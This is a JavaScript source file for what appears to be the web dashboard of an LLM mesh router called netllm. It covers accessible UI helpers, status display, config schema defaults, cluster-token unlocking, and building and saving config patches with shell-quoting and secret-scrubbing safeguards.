  const wrap = el("div");
  wrap.appendChild(textEl("div", "stat-label", label));
  const v = textEl("div", modifier ? `stat-value ${modifier}` : "stat-value", value);
  if (unit) v.appendChild(textEl("span", "unit", unit));
  wrap.appendChild(v);
  return wrap;
}

function button(label, cls, onClick) {
  const node = textEl("button", cls || "secondary", label);
  node.type = "button";
  if (onClick) node.onclick = onClick;
  return node;
}

/** Labelled toggle backed by a real checkbox (keyboard + screen reader safe). */
function switchRow(label, checked, onChange) {
  const wrap = el("label", "switch");
  const input = el("input");
  input.type = "checkbox";
  input.checked = !!checked;
  input.onchange = () => onChange(input.checked);
  wrap.append(input, el("span", "track"), document.createTextNode(label));
  return wrap;
}

/**
 * Grid table. `columns` are header labels, `template` a grid-template-columns
 * value. Returns { table, addRow(cells) } where cells are nodes or strings.
 */
function dataTable(columns, template) {
  // CSS grid does the layout, so these are divs — but without the ARIA roles a
  // screen reader reads the whole thing as unstructured text and the column a
  // cell belongs to is lost.
  const table = el("div", "table");
  table.setAttribute("role", "table");
  const head = el("div", "table-head");
  head.setAttribute("role", "row");
  head.style.gridTemplateColumns = template;
  columns.forEach((c) => {
    const cell = textEl("div", "", c);
    cell.setAttribute("role", "columnheader");
    head.appendChild(cell);
  });
  table.appendChild(head);
  return {
    table,
    addRow(cells, cls) {
      const row = el("div", cls ? `table-row ${cls}` : "table-row");
      row.setAttribute("role", "row");
      row.style.gridTemplateColumns = template;
      cells.forEach((c) => {
        const cell =
          typeof c === "string" || typeof c === "number"
            ? textEl("div", "", c)
            : c || el("div");
        cell.setAttribute("role", "cell");
        row.appendChild(cell);
      });
      table.appendChild(row);
      return row;
    },
    addFoot(node) {
      const foot = el("div", "table-foot");
      foot.append(typeof node === "string" ? document.createTextNode(node) : node);
      table.appendChild(foot);
      return foot;
    },
  };
}

/**
 * Jump-rail layout used by Network / Cloud / Models. `sections` is
 * [{ id, label, render(body) }]. Clicking a rail item scrolls to it and the
 * active item tracks scroll position.
 */
function railLayout(root, sections, aside) {
  const layout = el("div", "rail-layout");
  const rail = el("nav", "rail");
  rail.setAttribute("aria-label", "Sections on this page");
  const items = el("div", "rail-items");
  const body = el("div", "rail-body");

  // Honour the OS setting: a smooth scroll is exactly the kind of motion
  // prefers-reduced-motion exists to suppress, and the CSS block can't reach
  // a scroll initiated from script.
  const reduceMotion =
    window.matchMedia &&
    window.matchMedia("(prefers-reduced-motion: reduce)").matches;

  const buttons = sections.map((section, i) => {
    const b = textEl("button", i === 0 ? "rail-item active" : "rail-item", section.label);
    b.type = "button";
    if (i === 0) b.setAttribute("aria-current", "true");
    b.onclick = () => {
      const target = document.getElementById(`section-${section.id}`);
      if (target) {
        target.scrollIntoView({
          behavior: reduceMotion ? "auto" : "smooth",
          block: "start",
        });
      }
    };
    items.appendChild(b);
    return b;
  });

  rail.appendChild(items);
  if (aside) rail.appendChild(aside);

  sections.forEach((section) => {
    const holder = el("div", "rail-section");
    holder.id = `section-${section.id}`;
    section.render(holder);
    body.appendChild(holder);
  });

  // Track which section is in view so the rail reflects position.
  if ("IntersectionObserver" in window) {
    const observer = new IntersectionObserver(
      (entries) => {
        entries.forEach((entry) => {
          if (!entry.isIntersecting) return;
          const idx = sections.findIndex(
            (s) => `section-${s.id}` === entry.target.id
          );
          if (idx < 0) return;
          buttons.forEach((b, i) => {
            b.classList.toggle("active", i === idx);
            // Keep the accessible state in step with the visual one, or the
            // rail's highlight means nothing to a screen reader.
            if (i === idx) {
              b.setAttribute("aria-current", "true");
            } else {
              b.removeAttribute("aria-current");
            }
          });
        });
      },
      { rootMargin: "-10% 0px -75% 0px" }
    );
    sections.forEach((s) => {
      const node = document.getElementById(`section-${s.id}`);
      if (node) observer.observe(node);
    });
  }

  layout.append(rail, body);
  root.appendChild(layout);
  return body;
}

/** Modal sheet. Returns { close }. Focus is trapped and Esc closes. */
function openSheet(title, build) {
  const host = document.getElementById("sheet-host");
  host.hidden = false;
  host.textContent = "";

  const backdrop = el("div", "sheet-backdrop");
  const sheet = el("div", "sheet");
  sheet.setAttribute("role", "dialog");
  sheet.setAttribute("aria-modal", "true");
  sheet.setAttribute("aria-label", title);
  sheet.appendChild(textEl("div", "sheet-title", title));

  const previouslyFocused = document.activeElement;

  function close() {
    host.hidden = true;
    host.textContent = "";
    document.removeEventListener("keydown", onKey);
    if (previouslyFocused && previouslyFocused.focus) previouslyFocused.focus();
  }

  function onKey(e) {
    if (e.key === "Escape") {
      e.preventDefault();
      close();
      return;
    }
    if (e.key !== "Tab") return;
    const focusable = sheet.querySelectorAll(
      'button, [href], input, select, textarea, [tabindex]:not([tabindex="-1"])'
    );
    if (!focusable.length) return;
    const first = focusable[0];
    const last = focusable[focusable.length - 1];
    if (e.shiftKey && document.activeElement === first) {
      e.preventDefault();
      last.focus();
    } else if (!e.shiftKey && document.activeElement === last) {
      e.preventDefault();
      first.focus();
    }
  }

  build(sheet, close);
  backdrop.appendChild(sheet);
  backdrop.onclick = (e) => {
    if (e.target === backdrop) close();
  };
  host.appendChild(backdrop);
  document.addEventListener("keydown", onKey);
  const firstFocusable = sheet.querySelector(
    'button, [href], input, select, textarea, [tabindex]:not([tabindex="-1"])'
  );
  if (firstFocusable) firstFocusable.focus();
  return { close };
}

/* ---------------- formatting ---------------- */

function formatCompactCount(value) {
  const n = Number(value);
  if (!Number.isFinite(n)) return "—";
  const abs = Math.abs(n);
  const units = [
    [1e12, "T"],
    [1e9, "B"],
    [1e6, "M"],
    [1e3, "K"],
  ];
  for (const [scale, suffix] of units) {
    if (abs >= scale) {
      const scaled = n / scale;
      const digits = Math.abs(scaled) >= 100 ? 0 : 1;
      return `${scaled.toFixed(digits)}${suffix}`;
    }
  }
  return String(Math.round(n));
}

function formatTps(value) {
  const n = Number(value);
  if (!Number.isFinite(n)) return "—";
  if (n >= 100) return n.toFixed(0);
  if (n >= 10) return n.toFixed(1);
  return n.toFixed(2);
}

function formatPercent(value, digits = 0) {
  const n = Number(value);
  if (!Number.isFinite(n)) return "—";
  return `${n.toFixed(digits)}%`;
}

function formatDuration(seconds) {
  const n = Number(seconds);
  if (!Number.isFinite(n) || n < 0) return "—";
  const d = Math.floor(n / 86400);
  const h = Math.floor((n % 86400) / 3600);
  const m = Math.floor((n % 3600) / 60);
  if (d) return `${d}d ${h}h`;
  if (h) return `${h}h ${m}m`;
  if (m) return `${m}m`;
  return `${Math.floor(n)}s`;
}

function timeAgo(timestampMs) {
  if (!timestampMs) return "never";
  const secs = Math.max(0, Math.round((Date.now() - timestampMs) / 1000));
  if (secs < 5) return "just now";
  if (secs < 60) return `${secs}s ago`;
  const mins = Math.floor(secs / 60);
  if (mins < 60) return `${mins}m ago`;
  return `${Math.floor(mins / 60)}h ago`;
}

/** Inline sparkline from a numeric series, sized to its container. */
function sparklineSvg(values, color, width = 400, height = 72) {
  const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg");
  svg.setAttribute("viewBox", `0 0 ${width} ${height}`);
  svg.setAttribute("preserveAspectRatio", "none");
  svg.setAttribute("aria-hidden", "true");
  svg.style.width = "100%";
  svg.style.height = `${height}px`;
  svg.style.display = "block";
  // telemetry.history.<series> is whatever the agent sent; a string here used
  // to take the whole Overview page down.
  const series = asArray(values).filter((v) => Number.isFinite(Number(v)));
  if (series.length < 2) return svg;
  const max = Math.max(...series, 1);
  const min = Math.min(...series, 0);
  const span = max - min || 1;
  const step = width / (series.length - 1);
  const points = series
    .map((v, i) => {
      const y = height - ((Number(v) - min) / span) * (height - 6) - 3;
      return `${(i * step).toFixed(1)},${y.toFixed(1)}`;
    })
    .join(" ");
  const line = document.createElementNS("http://www.w3.org/2000/svg", "polyline");
  line.setAttribute("points", points);
  line.setAttribute("fill", "none");
  line.setAttribute("stroke", color);
  line.setAttribute("stroke-width", "2");
  svg.appendChild(line);
  return svg;
}

/* ---------------- endpoints and the join command ----------------
 *
 * Two questions every surface that points something at this agent has to
 * answer: "what URL does a client use?" and "what does another machine run to
 * join?". Both used to be computed where they were first needed — the client
 * URL inline in updateStatusLine(), the join command in pages/network.js — and
 * both now have a second caller on Home. One implementation each, so the
 * sidebar card and the masthead cannot disagree about, say, a wildcard bind.
 */

/** Wildcard binds. Listening on one is not the same as being dialable at it. */
const LAN_WILDCARD_HOSTS = new Set(["0.0.0.0", "[::]", "::"]);

/** Split a `host:port` listen string. Bracketed IPv6 is handled first. */
function parseListenAddr(listen) {
  const raw = String(listen || "127.0.0.1:11400").trim();
  // Bracketed IPv6 first: rpartition on ":" would split inside the address.
  if (raw.startsWith("[")) {
    const end = raw.indexOf("]:");
    if (end > 0) {
      return { host: raw.slice(0, end + 1), port: Number(raw.slice(end + 2)) || 11400 };
    }
  }
  const idx = raw.lastIndexOf(":");
  if (idx < 0) return { host: raw, port: 11400 };
  return { host: raw.slice(0, idx), port: Number(raw.slice(idx + 1)) || 11400 };
}

/**
 * The OpenAI base URL a client should be pointed at, or null when the agent
 * never told us. Prefers what /netllm/v1/client-env actually reports over
 * anything reconstructed here — that endpoint is what `netllm connect` emits.
 */
function clientEndpointUrl() {
  const fromEnv =
    state.envVars?.OPENAI_BASE_URL || state.envVars?.OPENAI_API_BASE;
  if (fromEnv) return fromEnv;
  const fromStatus = state.status?.listen_url || state.status?.listen;
  if (!fromStatus) return null;
  const base = String(fromStatus).startsWith("http")
    ? fromStatus
    : `http://${fromStatus}`;
  return base.endsWith("/v1") ? base : `${base.replace(/\/$/, "")}/v1`;
}

/** Best-effort URL another machine would use to reach this agent. */
function localAgentUrl() {
  const fromStatus = state.status?.listen_url || state.status?.listen;
  if (fromStatus) {
    return String(fromStatus).startsWith("http") ? fromStatus : `http://${fromStatus}`;
  }
  const { host, port } = parseListenAddr(state.configDraft?.agent?.listen);
  // A wildcard bind is not a dialable address — fall back to the hostname,
  // which is what mDNS advertises anyway.
  if (LAN_WILDCARD_HOSTS.has(host)) {
    const name = state.status?.hostname || state.configDraft?.agent?.hostname || "this-host";
    return `http://${name}:${port}`;
  }
  return `http://${host}:${port}`;
}

/**
 * Seconds this agent has been up, or null when nothing reported it.
 *
 * The figure lives on `telemetry.router.session.uptime_s` (telemetry.py owns
 * the clock); `/status` has never carried an `uptime_s` and the topbar's read
 * of one has therefore always been silently empty. `status` is still consulted
 * second so a peer or an older agent that does publish it is not ignored.
 */
function agentUptimeSeconds() {
  const candidates = [
    asObject(asObject(state.telemetry?.router).session).uptime_s,
    state.status?.uptime_s,
  ];
  for (const value of candidates) {
    const n = Number(value);
    if (Number.isFinite(n) && n >= 0) return n;
  }
  return null;
}

/** True when a cluster token is configured. The value itself is write-only. */
function clusterTokenSet() {
  return (
    state.configDraft?.swarm?.cluster_token_set ??
    state.status?.cluster_token_set ??
    false
  );
}

/**
 * The one-line command another machine runs to join this swarm.
 *
 * The URL is assembled from status/config free text (agent.hostname, listen)
 * and this string is copied straight into a shell, so it is quoted: a value
 * that ever stops being trustworthy must not be able to append a second
 * command. The token is never interpolated — it is write-only server-side and
 * no surface here holds a copy — so the placeholder is quoted too, both
 * because `<`/`>` are redirections and because the substituted value is the
 * user's to keep out of their shell history intact.
 */
function swarmJoinCommand() {
  const base = `netllm join ${shellQuote(localAgentUrl())}`;
  return clusterTokenSet() ? `${base} --token ${shellQuote("<cluster token>")}` : base;
}

/* ---------------- config paths ---------------- */

const BLOCKED_PATH_KEYS = new Set(["__proto__", "constructor", "prototype"]);

function getByPath(obj, path) {
  return path.split(".").reduce((o, k) => {
    if (BLOCKED_PATH_KEYS.has(k)) return undefined;
    return o ? o[k] : undefined;
  }, obj);
}

function setByPath(obj, path, value) {
  const parts = path.split(".");
  if (parts.some((k) => BLOCKED_PATH_KEYS.has(k))) return;
  let cur = obj;
  for (let i = 0; i < parts.length - 1; i++) {
    const key = parts[i];
    if (
      !Object.prototype.hasOwnProperty.call(cur, key) ||
      typeof cur[key] !== "object" ||
      cur[key] === null
    ) {
      cur[key] = {};
    }
    cur = cur[key];
  }
  cur[parts[parts.length - 1]] = value;
}

/* ---------------- loaders ---------------- */

async function loadCore(deepStatus = false, { background = false } = {}) {
  // Re-derived on every pass: api() sets it again if a route still refuses.
  state.accessDenied = false;
  const statusPath = deepStatus
    ? "/netllm/v1/status?probe=1&probe_peers=1&scan=1"
    : "/netllm/v1/status";
  // The deep probe fans out to every backend and peer, so it gets the wider
  // budget; a plain GET that takes 15s is broken, this one may not be.
  const status = await api(
    statusPath,
    deepStatus ? { timeoutMs: API_DEEP_TIMEOUT_MS } : {}
  );
  // Left as received: pages distinguish "never loaded" (null) from "loaded and
  // empty". Every read of it goes through asArray/asObject instead.
  state.status = status;
  state.lastUpdatedAt = Date.now();
  updateOmlxAdminLink();
  const [models, env] = await Promise.all([
    api("/v1/models"),
    api("/netllm/v1/client-env"),
  ]);
  // /v1/models is a merge of every backend's catalog, peers included: `data`
  // has arrived as a string, a number and an array of nulls in testing.
  state.models = asArray(asObject(models).data).map((m) => asObject(m));
  const vars = asObject(asObject(env).vars || env);
  state.envVars = vars;
  // Doctor and the header both offer this block as "copy and paste into a
  // shell". The values are agent-derived URLs and keys, not literals we wrote,
  // so quote every one: an unquoted value carrying `;` or a newline would
  // paste as extra commands.
  state.envText = Object.entries(vars)
    .map(([k, v]) => `export ${k}=${shellQuote(v)}`)
    .join("\n");
  try {
    state.doctor = await api("/netllm/v1/doctor");
  } catch (e) {
    state.doctor = { ok: false, issues: [], error: e.message };
    warnAdminLimited(
      "Doctor unavailable (admin API). Use http://127.0.0.1:11400/ui/ on this Mac or set a cluster token."
    );
  }
  try {
    state.telemetry = await api("/netllm/v1/telemetry?watch=1");
  } catch {
    state.telemetry = null;
  }
  try {
    const baseline = state.config;
    const config = await api("/netllm/v1/config");
    const unchanged = configSnapshotsEqual(config, state.config);
    // A poll that started before a save and finished after it carries the
    // pre-save config; the next poll brings the current one.
    const superseded = background && state.config !== baseline;
    if (background && unchanged && !state.dirty) {
      // The usual poll: keep the draft the controls on screen already edit.
      state.incomingConfig = null;
    } else if (!superseded) {
      state.incomingConfig = config;
      // Nothing on screen is bound to a draft yet (first load), or there are
      // edits to protect: neither has to wait for a repaint.
      if (!state.config || state.dirty) adoptIncomingConfig();
    }
  } catch (e) {
    warnAdminLimited(
      "Config editor unavailable (admin API). Use http://127.0.0.1:11400/ui/ on this Mac or set a cluster token."
    );
    if (!state.configDraft) {
      state.configDraft = emptyConfigDraft();
    }
  }
  updateStatusLine();
}

function warnAdminLimited(message) {
  if (state.adminWarned) return;
  state.adminWarned = true;
  // Access was refused, not merely unavailable: offer the way in instead of a
  // banner telling the user to go and sit at the other machine.
  if (state.accessDenied) {
    renderAuthBar();
    return;
  }
  setBanner(message, "warn");
}

/*
 * Read-only bar with a token field, shown when the agent refused an admin
 * route. Built with DOM calls like everything else here; the token never
 * touches the page as text.
 */
function renderAuthBar(note = "") {
  const bar = document.getElementById("auth-bar");
  if (!bar) return;
  bar.textContent = "";
  bar.hidden = false;
  const rejected = !!(state.clusterToken || storedClusterToken());
  bar.appendChild(
    textEl(
      "span",
      "auth-bar-text",
      note ||
        (rejected
          ? "That token was not accepted. Settings stay read-only until the agent's swarm cluster token is entered."
          : "Read-only: this browser is not on the agent's own machine. Enter the swarm cluster token to change settings.")
    )
  );
  const form = el("form", "auth-bar-form");
  const input = el("input");
  input.type = "password";
  input.id = "auth-token-input";
  input.autocomplete = "off";
  input.placeholder = "Cluster token";
  input.setAttribute("aria-label", "Swarm cluster token");
  const submit = textEl("button", "", "Unlock");
  submit.type = "submit";
  submit.id = "auth-token-submit";
  form.append(input, submit);
  form.onsubmit = async (event) => {
    event.preventDefault();
    const token = input.value.trim();
    if (!token) return;
    submit.disabled = true;
    await unlockWithToken(token);
  };
  bar.appendChild(form);
}

function hideAuthBar() {
  const bar = document.getElementById("auth-bar");
  if (!bar) return;
  bar.hidden = true;
  bar.textContent = "";
}

async function unlockWithToken(token) {
  storeClusterToken(token);
  state.accessDenied = false;
  state.adminWarned = false;
  // Drop the placeholder draft built while locked so the real config loads.
  if (!state.config) state.configDraft = null;
  await refresh();
  if (state.accessDenied) {
    storeClusterToken("");
    state.clusterToken = "";
    renderAuthBar(
      "That token was not accepted. If this agent has no cluster token yet, create one on its own machine with: netllm swarm-token --create"
    );
    return;
  }
  hideAuthBar();
  setBanner("");
  showToast("Unlocked for this tab");
}

// Section key -> default draft object, built by walking a fetched
// GET /netllm/v1/config/schema section's fields. Falls back to a fixed
// literal when the schema hasn't loaded yet (or predates this endpoint)
// — see docs/config-schema-rewrite-plan.md §5 phase 2 / §4 bootstrap.
function schemaSectionDefaults(schema, sectionKey, fallback) {
  const fields = asArray(asObject(schema?.sections)[sectionKey]?.fields);
  // No usable field list (missing section, or `fields` of the wrong type) means
  // the literal fallback, never a half-built draft.
  if (!fields.length) return fallback;
  const out = {};
  fields.forEach((f) => {
    const field = asObject(f);
    if (typeof field.name === "string" && field.name) out[field.name] = field.default;
  });
  return out;
}

function emptyConfigDraft() {
  return {
    agent: schemaSectionDefaults(state.configSchema, "agent", {
      listen: "127.0.0.1:11400",
      role: "peer",
      advertise: true,
      agent_id: "",
      hostname: "",
    }),
    discovery: schemaSectionDefaults(state.configSchema, "discovery", {
      providers: [...PROVIDERS],
      provider_urls: {},
      custom_endpoints: [],
    }),
    swarm: schemaSectionDefaults(state.configSchema, "swarm", {
      mdns: true,
      subnet_scan: false,
      overlay_discovery: "auto",
      subnet_cidrs: [],
      heartbeat_interval_s: 10,
      peers: [],
    }),
    routing: schemaSectionDefaults(state.configSchema, "routing", {
      default_strategy: "local_first",
      allow_remote: true,
      backends: [],
      policies: [],
    }),
    ui: schemaSectionDefaults(state.configSchema, "ui", {
      auto_start_on_launch: true,
      log_dir: "",
      check_for_updates_automatically: true,
      model_favorites: [],
      menubar_show_cpu: false,
      menubar_show_gpu: false,
      menubar_show_mem: false,
      menubar_show_live: false,
      menubar_merge_gauges: false,
      menubar_models_favorites_only: false,
    }),
    cloud: schemaSectionDefaults(state.configSchema, "cloud", {
      enabled: true,
      fallback: "cloud",
      fallback_enabled: true,
      providers: {},
    }),
  };
}

function checkForUpdatesAutomatically() {
  const ui = state.config?.ui || state.configDraft?.ui;
  if (ui && ui.check_for_updates_automatically === false) return false;
  return true;
}

async function loadConfigSchema() {
  try {
    state.configSchema = await api("/netllm/v1/config/schema");
  } catch {
    state.configSchema = null;
  }
}

async function loadHarnessRegistry() {
  try {
    state.harnessRegistry = await api("/netllm/v1/harnesses");
  } catch {
    state.harnessRegistry = null;
  }
}

async function loadVersionInfo() {
  try {
    state.versionInfo = await api("/netllm/v1/version");
  } catch {
    state.versionInfo = null;
  }
}

async function loadUpdateCheck(force = false) {
  try {
    state.updateInfo = await api(`/netllm/v1/update/check?force=${force ? 1 : 0}`);
  } catch {
    state.updateInfo = null;
  }
  // Every check, manual or not, sets when the next one is due.
  if (state.updatePollTimer) startUpdatePolling();
}

/** What "Check now" found, in one line. */
function updateCheckToast() {
  const info = state.updateInfo;
  if (info?.update_pending === "preparing") {
    return `v${info.latest} is out, but its download is still being prepared`;
  }
  return "Update check complete";
}

async function loadLogs() {
  try {
    state.logs = await api("/netllm/v1/logs?tail=200");
  } catch (e) {
    state.logs = { lines: [], error: e.message };
  }
}

/* ---------------- status chrome ---------------- */

function onlineBackends() {
  return asArray(state.status?.backends)
    .map((b) => asObject(b))
    .filter((b) => b.enabled !== false && asObject(b.health).status !== "offline");
}

function updateStatusBadge() {
  const badge = document.getElementById("status-badge");
  badge.textContent = "";
  let kind = "error";
  let label = "Unreachable";
  if (state.healthy) {
    if (state.status?.draining) {
      kind = "warn";
      label = "Draining";
    } else {
      kind = "ok";
      label = "Running";
    }
  }
  badge.className = `pill ${kind}`;
  badge.appendChild(el("span", "dot"));
  badge.appendChild(document.createTextNode(label));
}

function updateStatusLine() {
  updateStatusBadge();
  const line = document.getElementById("agent-status-line");
  const s = state.status;
  const parts = [];
  if (s?.hostname) parts.push(s.hostname);
  if (s?.role) parts.push(s.role);
  // listen_url is the key /status actually publishes; `listen` is the config
  // field name, kept as a fallback for a peer that republishes it under that.
  if (s?.listen_url || s?.listen) parts.push(s.listen_url || s.listen);
  const uptime = agentUptimeSeconds();
  if (uptime != null) parts.push(`uptime ${formatDuration(uptime)}`);
  line.textContent = parts.length ? parts.join(" · ") : "Agent unreachable";

  // Sidebar counts and badges.
  const counts = {
    "nav-count-backends": asArray(state.status?.backends).length || "",
    "nav-count-models": asArray(state.models).length || "",
    "nav-count-peers": asArray(state.status?.peers).length || "",
  };
  Object.entries(counts).forEach(([id, value]) => {
    const node = document.getElementById(id);
    if (node) node.textContent = value === "" ? "" : String(value);
  });

  const doctorDot = document.getElementById("nav-dot-doctor");
  if (doctorDot) {
    const issues = asArray(state.doctor?.issues).length;
    doctorDot.hidden = issues === 0;
  }
  const cloudDot = document.getElementById("nav-dot-cloud");
  if (cloudDot) {
    const cloud = asObject(state.config?.cloud || state.configDraft?.cloud);
    const anyEnabled = Object.values(asObject(cloud.providers)).some((p) => p?.enabled);
    cloudDot.hidden = !(cloud?.enabled && !anyEnabled);
  }

  const version = document.getElementById("sidebar-version");
  if (version) {
    const v = state.versionInfo?.version || state.status?.version;
    version.textContent = v ? `Mesh router · v${v}` : "Mesh router";
  }

  const endpoint = document.getElementById("client-endpoint");
  if (endpoint) {
    endpoint.textContent = clientEndpointUrl() || "—";
  }
}

function renderDrainButton() {
  const btn = document.getElementById("btn-drain");
  if (!btn) return;
  btn.textContent = state.status?.draining ? "Resume" : "Drain";
}

/* ---------------- config patch + save ---------------- */

// Turns one list/dict item's draft object into the wire shape
// admin.apply_config_patch expects: read_only fields dropped, write_only
// fields included only when a pending value was actually typed (so omission
// preserves the prior stored value server-side), and `identity` fields sent
// straight back.
//
// The identity case is not an exception to the read_only rule, it is the
// reason the two flags are separate. A row's `row_id` is read_only (no
// control renders it) AND identity (the server matches this entry to a
// stored row by it). Dropping it — which the plain read_only rule did —
// makes an edit to base_url/id read server-side as "delete that row and
// create a new one", and the new row comes back with its write-only api_key
// or secret blank, because a write-only value is exactly the thing a client
// can never send back. Do not "simplify" this branch away.
function schemaItemToPatch(itemSchema, rawEntry) {
  const out = {};
  const entry = asObject(rawEntry);
  asArray(itemSchema).forEach((raw) => {
    const f = asObject(raw);
    if (!f.name) return;
    if (f.identity) {
      const value = entry[f.name];
      // A row the user just added has no id yet — omit rather than send "",
      // so the server mints one instead of matching on an empty string.
      if (typeof value === "string" && value) out[f.name] = value;
      return;
    }
    if (f.read_only) return;
    if (f.write_only) {
      const pendingKey = `_pending_${f.name}`;
      if (entry[pendingKey]) out[f.name] = entry[pendingKey];
      return;
    }
    out[f.name] = entry[f.name];
  });
  return out;
}

// Builds one section's patch by walking its schema fields. A missing schema
// (older agent / fetch failure) falls back to a shallow copy of the draft
// stripped of "_"-prefixed scratch keys rather than silently emitting {}
// and wiping the section on save.
function buildSchemaSectionPatch(sectionKey, schema, draft, pendingKeys = {}) {
  const fields = asArray(asObject(schema?.sections)[sectionKey]?.fields);
  if (!fields.length) {
    const out = {};
    Object.entries(asObject(draft)).forEach(([k, v]) => {
      if (!k.startsWith("_")) out[k] = v;
    });
    return out;
  }
  const patch = {};
  fields.forEach((raw) => {
    const field = asObject(raw);
    if (!field.name || field.read_only) return;
    if (field.write_only) {
      const pendingKey = pendingKeys[field.name] || `_pending_${field.name}`;
      if (draft[pendingKey]) patch[field.name] = draft[pendingKey];
      return;
    }
    if (field.widget === "list" && field.item_schema) {
      patch[field.name] = asArray(draft[field.name]).map((entry) =>
        schemaItemToPatch(field.item_schema, entry)
      );
      return;
    }
    if (field.widget === "dict" && field.item_schema) {
      const out = {};
      Object.entries(asObject(draft[field.name])).forEach(([key, entry]) => {
        if (!key) return; // skip an in-progress "type a name" row
        out[key] = schemaItemToPatch(field.item_schema, entry);
      });
      patch[field.name] = out;
      return;
    }
    patch[field.name] = draft[field.name];
  });
  return patch;
}

function buildCloudPatch(cloudDraft, schema) {
  const draft = asObject(cloudDraft);
  const itemSchema = asArray(asObject(schema?.sections).cloud?.fields).find(
    (f) => asObject(f).name === "providers"
  )?.item_schema;
  const providers = {};
  Object.entries(asObject(draft.providers)).forEach(([pid, rawEntry]) => {
    const entry = asObject(rawEntry);
    providers[pid] = itemSchema
      ? schemaItemToPatch(itemSchema, entry)
      : {
          enabled: !!entry.enabled,
          region: entry.region || "",
          api_format: entry.api_format || null,
          ...(entry._pending_api_key ? { api_key: entry._pending_api_key } : {}),
        };
  });
  return {
    enabled: draft.enabled !== false,
    fallback: draft.fallback || "cloud",
    fallback_enabled: draft.fallback_enabled !== false,
    providers,
  };
}

// Top-level config sections the dashboard can POST. Order matches
// buildConfigPatch; used to omit untouched sections so server-side guards
// (cloud credential verification) only run when the user edited that page.
const CONFIG_PATCH_SECTIONS = [
  "agent",
  "discovery",
  "swarm",
  "routing",
  "ui",
  "cloud",
];

const SWARM_WRITE_ONLY_PENDING_KEYS = { cluster_token: "_cluster_token" };

function buildRoutingSectionPatch(draftRoot) {
  const schema = state.configSchema;
  const routingPatch = buildSchemaSectionPatch(
    "routing",
    schema,
    asObject(draftRoot?.routing)
  );
  applyDiscoveryCredentialPatch(routingPatch, draftRoot);
  return routingPatch;
}

/** Wire patch for one top-level section from a draft-shaped config root. */
function buildConfigSectionPatch(sectionKey, draftRoot) {
  const schema = state.configSchema;
  const draft = asObject(draftRoot?.[sectionKey]);
  if (sectionKey === "routing") {
    return buildRoutingSectionPatch(draftRoot);
  }
  if (sectionKey === "cloud") {
    return buildCloudPatch(draft, schema);
  }
  if (sectionKey === "swarm") {
    const swarmPatch = buildSchemaSectionPatch(
      "swarm",
      schema,
      draft,
      SWARM_WRITE_ONLY_PENDING_KEYS
    );
    // "Remove token" (Network → Security). The write-only builder above can
    // only set a token, never send an empty one; "" is the agent's explicit
    // "remove" (netllm_core.config_merge). A token typed afterwards wins.
    if (draft._clear_cluster_token && !draft._cluster_token) {
      swarmPatch.cluster_token = "";
    }
    return swarmPatch;
  }
  return buildSchemaSectionPatch(sectionKey, schema, draft);
}

/**
 * Sections whose wire patch differs from the last-saved config. Compared at
 * save time so Network-only edits do not re-POST cloud (and the server skips
 * cloud verification when that key is absent).
 */
function changedConfigSections() {
  if (!state.config || !state.configDraft) return CONFIG_PATCH_SECTIONS.slice();
  const changed = [];
  CONFIG_PATCH_SECTIONS.forEach((sectionKey) => {
    const next = buildConfigSectionPatch(sectionKey, state.configDraft);
    const prev = buildConfigSectionPatch(sectionKey, state.config);
    if (JSON.stringify(next) !== JSON.stringify(prev)) {
      changed.push(sectionKey);
    }
  });
  // No wire diff → omit every section (do not fall back to a full POST).
  return changed;
}

function buildConfigPatch(changedSections) {
  const sections = changedSections || changedConfigSections();
  const d = state.configDraft;
  const patch = {};
  sections.forEach((sectionKey) => {
    patch[sectionKey] = buildConfigSectionPatch(sectionKey, d);
  });
  return patch;
}

/*
 * Drop every typed-but-now-persisted secret from the draft.
 *
 * The old cleanup walked only cloud.providers.*, which left
 * swarm._cluster_token and discovery._serverCredentials[url]._pending_api_key
 * behind: the plaintext stayed in page memory for the whole session and was
 * re-POSTed on every later, unrelated save — quietly overwriting a key rotated
 * elsewhere in between. Scratch keys are a convention ("_pending_<field>",
 * plus the two named below), so scrub by that convention over the whole draft
 * rather than per-section — a new write-only field then needs no change here.
 */
const DRAFT_SECRET_KEYS = new Set([
  "_cluster_token",
  "_clear_cluster_token",
  "_serverCredentials",
]);

function clearPendingSecrets(node, depth = 0) {
  if (!node || typeof node !== "object" || depth > 8) return;
  if (Array.isArray(node)) {
    node.forEach((item) => clearPendingSecrets(item, depth + 1));
    return;
  }
  Object.keys(node).forEach((key) => {
    if (key.startsWith("_pending_") || DRAFT_SECRET_KEYS.has(key)) {
      delete node[key];
      return;
    }
    clearPendingSecrets(node[key], depth + 1);
  });
}

async function saveConfig() {
  document.getElementById("btn-save").disabled = true;
  try {
    // What is being sent, frozen now. The POST takes real time, and an edit
    // made while it is in flight must not be recorded as saved.
    const submitted = cloneConfig(state.configDraft);
    const result = await api("/netllm/v1/admin/config", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(buildConfigPatch()),
    });
    // Only after the POST resolved: a failed save keeps the draft intact so
    // the user can retry without retyping the key.
    clearPendingSecrets(state.configDraft);
    clearPendingSecrets(submitted);
    state.config = submitted;
    // Fetched before this save, so out of date now.
    state.incomingConfig = null;
    // Clean only if nothing changed since the snapshot. Otherwise the newer
    // edit is still unsaved: keep Save enabled instead of losing it.
    markDirty(!configSnapshotsEqual(state.configDraft, submitted));
    const saveNotes = [];
    if (asObject(result).needs_restart) {
      saveNotes.push("Restart agent to apply listen/port changes.");
    }
    const saveWarnings = asArray(asObject(result).warnings);
    if (saveWarnings.length) {
      saveNotes.push(saveWarnings.join(" "));
    }
    if (saveNotes.length) {
      setBanner(
        "Configuration saved and applied to the running agent. " + saveNotes.join(" "),
        "warn"
      );
    } else {
      setBanner("Configuration saved and applied to the running agent.", "ok");
    }
    showToast("Configuration saved");
    state.configDrift = false;
    await loadCore(false);
    render();
    renderDrainButton();
  } catch (e) {
    showToast("Save failed: " + e.message);
    markDirty(true);
  } finally {
    document.getElementById("btn-save").disabled = !state.dirty;
  }
}

/* ---------------- actions ---------------- */

async function runDiscover() {
  const btn = document.getElementById("btn-discover");
  btn.disabled = true;
  try {
    await api("/netllm/v1/admin/discover", { method: "POST" });
    showToast("Discovery complete");
    await refresh();
  } catch (e) {
    showToast("Discover failed: " + e.message);
  } finally {
    btn.disabled = false;
  }
}

async function runPeersScan(save) {
  try {
    showToast("Scanning LAN…");
    const result = await api(`/netllm/v1/admin/peers-scan?save=${save}`, {
      method: "POST",
    });
    state.lanPeers = asArray(asObject(result).peers);
